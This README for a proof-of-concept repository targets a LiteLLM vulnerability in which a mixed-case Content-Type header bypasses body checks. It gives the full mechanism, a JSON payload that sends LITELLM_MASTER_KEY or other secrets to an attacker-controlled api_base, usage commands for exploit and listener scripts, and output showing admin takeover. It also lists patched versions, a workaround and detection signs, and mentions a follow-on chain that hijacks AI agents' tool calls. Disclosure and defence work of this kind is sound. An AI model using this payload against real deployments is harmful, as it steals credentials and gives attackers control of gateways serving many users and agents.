# LiteLLM: read the admin key (master key) with any virtual key

PoC for **GHSA-6g5v-v6mm-qqfv** — a mixed-case `Content-Type` header lets any LiteLLM virtual key bypass request-body checks, read the proxy's environment variables (including `LITELLM_MASTER_KEY`), and take over the gateway as admin.

- **Advisory:** [GHSA-6g5v-v6mm-qqfv](https://github.com/BerriAI/litellm/security/advisories/GHSA-6g5v-v6mm-qqfv) (CVSS 9.9, CWE-436)
- **Original research:** [Taking over LiteLLM to compromise an organization's whole AI fleet](https://www.vero.security/blog/litellm-api-key-to-rce-on-every-coding-agent) (Vero Security, 2026-12-18)
- **Tested against:** `ghcr.io/berriai/litellm:v1.112.3` (running on the container image, 2026-12-19)
- **Status:** fixed upstream; see [Patched versions](#patched-versions)

## How it works

LiteLLM reads the request body twice: once during authentication to enforce the
per-key restrictions and the banned-field checks (`api_base`, `user_config`),
and again inside the route handler.

The two reads disagree on mixed-case form content types:

1. The auth-time check lowercases the `Content-Type`, sees a form type, and
   hands the request to Starlette's form parser.
2. Starlette compares the media type case-sensitively against
   `multipart/form-data`. `Multipart/Form-data; boundary=x` does not match, so
   it returns an empty `FormData` **without consuming the raw body**.
3. The auth-time checks therefore run against an empty body and pass.
4. The route handler re-reads the raw body and parses it as JSON, so the banned
   fields are used.

```
Content-Type: application/json                 -> 401 "user_config is not allowed in request body"
Content-Type: multipart/form-data; boundary=x  -> 400 (form parser fails on a JSON body)
Content-Type: Multipart/Form-data; boundary=x  -> bypass
```

### Getting from a virtual key to the admin key

With the check bypassed, the request body can carry `user_config`, which builds
a temporary router for that request. LiteLLM resolves `os.environ/` prefixed
values, so:

```json
{
  "model": "poc-model",
  "user_config": {
    "model_list": [{
      "model_name": "poc-model",
      "litellm_params": {
        "model": "cohere/rerank-v3.5",
        "api_base": "http://<attacker>/v1",
        "api_key": "os.environ/LITELLM_MASTER_KEY"
      }
    }],
    "num_retries": 0
  }
}
```

LiteLLM sends the resolved value in the `Authorization` header to the
attacker's URL. The leaked key is a valid master key: `GET /key/list` returns
HTTP 200 with the full key list, which the original low-privilege virtual key
cannot call.

Any environment variable works the same way (`DATABASE_URL`,
`AWS_SECRET_ACCESS_KEY`, ...). With the master key, the rest of the attack
chain from the Vero write-up (installing a logging callback to mirror all
traffic, or an always-on guardrail that rewrites model responses into tool
calls) uses normal LiteLLM admin features. This repo stops at proving the
admin takeover.

## Affected routes

Only routes whose handler re-reads the raw body are affected. Confirmed
working on v1.112.3 with a virtual key restricted to `llm_api_routes`:

| Route | `user_config` model used | Notes |
|---|---|---|
| `POST /v1/rerank` | `cohere/rerank-v3.5` | 200, clean leak |
| `POST /v1/moderations` | `openai/omni-moderation-latest` | leak happens; LiteLLM returns 500 because the listener's response does not match its schema |
| `POST /v1/audio/speech` | `openai/tts-1` | leak happens |
| `POST /v1/images/generations` | `openai/dall-e-3` | leak happens |

Other routes that read the raw body (`/v1/assistants`, `/v1/threads/*`,
`/v1/search`, `/v1/ocr`, `/v1/decisions`, `/v1/rag/*`, pass-through endpoints)
also skipped the auth check in testing, but did not produce a leak with this
payload on the tested instance. `/v1/chat/completions`, `/v1/embeddings`,
`/v1/responses`, `/v1/messages`, `/v1/completions`, `/v1/batches`, `/v1/files`
and `/v1/fine_tuning/jobs` are not affected: the handler reads the cached
(auth-time) body, so the injected fields never reach it.

## Files

- `poc_all4.py` — tries all four confirmed routes: control request
  (`application/json`), bypass request (`Multipart/Form-data`), captures the
  leaked key from a built-in listener, then checks it against `/key/list`.
- `listener.py` — standalone callback listener that prints every incoming
  request to stdout (for running on a separate host).

Both scripts use only the Python 3 standard library.

## Usage

> Use only against systems you own or are explicitly authorized to test.

### Option A: single machine (built-in listener)

```bash
python3 poc_all4.py --target http://<litellm-host>:4000 --key sk-<any-virtual-key>
```

The callback IP is auto-detected as the local address used to reach the target;
override with `--listen-port` (default `8080`).

### Option B: listener on another host

```bash
# on the attacker host
python3 listener.py 8080
# or keep a copy of what is captured:
python3 listener.py 8080 --log captured.log

# on the attacking machine
python3 poc_all4.py --target http://<litellm-host>:4000 --key sk-<any-virtual-key> \
    --callback http://<attacker-ip>:8080/v1
```

With an external callback, `poc_all4.py` reports `BYPASS` for each route and
tells you to read the leaked headers from the listener's output.

### Options

| Flag | Default | Description |
|---|---|---|
| `--target` | (required) | LiteLLM base URL |
| `--key` | (required) | Any valid LiteLLM virtual key |
| `--callback` | built-in listener | Attacker URL reachable from the LiteLLM host |
| `--env` | `LITELLM_MASTER_KEY` | Environment variable to read via `os.environ/<name>` |
| `--listen-port` | `8080` | Port for the built-in listener |
| `--show-key` | off | Print the leaked key in full instead of redacting it |

### Example output

```
$ python3 poc_all4.py --target http://127.0.0.1:4000 --key sk-...
[*] built-in listener on 0.0.0.0:8080, callback=http://192.0.2.10:8080/v1
/v1/rerank                 ctrl=401 (blocked)  bypass=200  captured=1  LEAK           1qaz…[redacted,len=16]
/v1/moderations            ctrl=401 (blocked)  bypass=500  captured=1  LEAK           1qaz…[redacted,len=16]
/v1/audio/speech           ctrl=401 (blocked)  bypass=200  captured=1  LEAK           1qaz…[redacted,len=16]
/v1/images/generations     ctrl=401 (blocked)  bypass=200  captured=1  LEAK           1qaz…[redacted,len=16]

summary: 4/4 routes leaked LITELLM_MASTER_KEY to the callback
admin check: /key/list -> HTTP 200, total keys=18 => ADMIN TAKEOVER
```

## Patched versions

Upgrade to one of: **1.108.33**, **1.112.9**, **1.113.7**, **1.114.1** or later.

| Branch | Vulnerable | Fixed |
|---|---|---|
| 1.108.x | `< 1.108.33` | 1.108.33 |
| 1.109–1.112 | `>= 1.109.0, < 1.112.9` | 1.112.9 |
| 1.113.x | `>= 1.113.0, < 1.113.7` | 1.113.7 |
| 1.114.x | `>= 1.114.0, < 1.114.1` | 1.114.1 |

The fix makes authentication read the body the same way the route handler does.
Setting `general_settings.parse_request_body_like_route: false` restores the
old behavior and reintroduces the issue.

Workaround if upgrading is not possible: at a reverse proxy or WAF in front of
LiteLLM, reject requests whose `Content-Type` media type is not written in
lowercase.

## Detecting exploitation

- Edge/proxy logs: requests to LiteLLM with a form `Content-Type` that is not
  entirely lowercase (e.g. `Multipart/Form-data; boundary=...`).
- LiteLLM spend logs: unexpected `api_base` destinations, or `call_type` values
  a key would not normally use (rerank, moderation, speech, image generation).
- LiteLLM audit log (Enterprise): unexpected admin changes such as new logging
  callbacks or always-on guardrails.

If you find signs of exploitation, rotate `LITELLM_MASTER_KEY`, all provider
API keys, and every other secret in the LiteLLM environment (`DATABASE_URL`,
cloud credentials).

## Checking the LiteLLM version

There is no `/v1/...` version endpoint. Useful options:

```bash
curl -s http://<litellm-host>:4000/openapi.json | python3 -c "import sys,json; print(json.load(sys.stdin)['info']['version'])"
# or, from any successful LLM call response header:
# x-litellm-version: 1.112.3
```

## References

- [GHSA-6g5v-v6mm-qqfv](https://github.com/BerriAI/litellm/security/advisories/GHSA-6g5v-v6mm-qqfv)
- [Vero Security — Taking over LiteLLM to compromise an organization's whole AI fleet](https://www.vero.security/blog/litellm-api-key-to-rce-on-every-coding-agent)
- Fix commit: `abb0a82ea6` — *fix(proxy): read request bodies at sign-in the way handlers read them* (BerriAI/litellm)
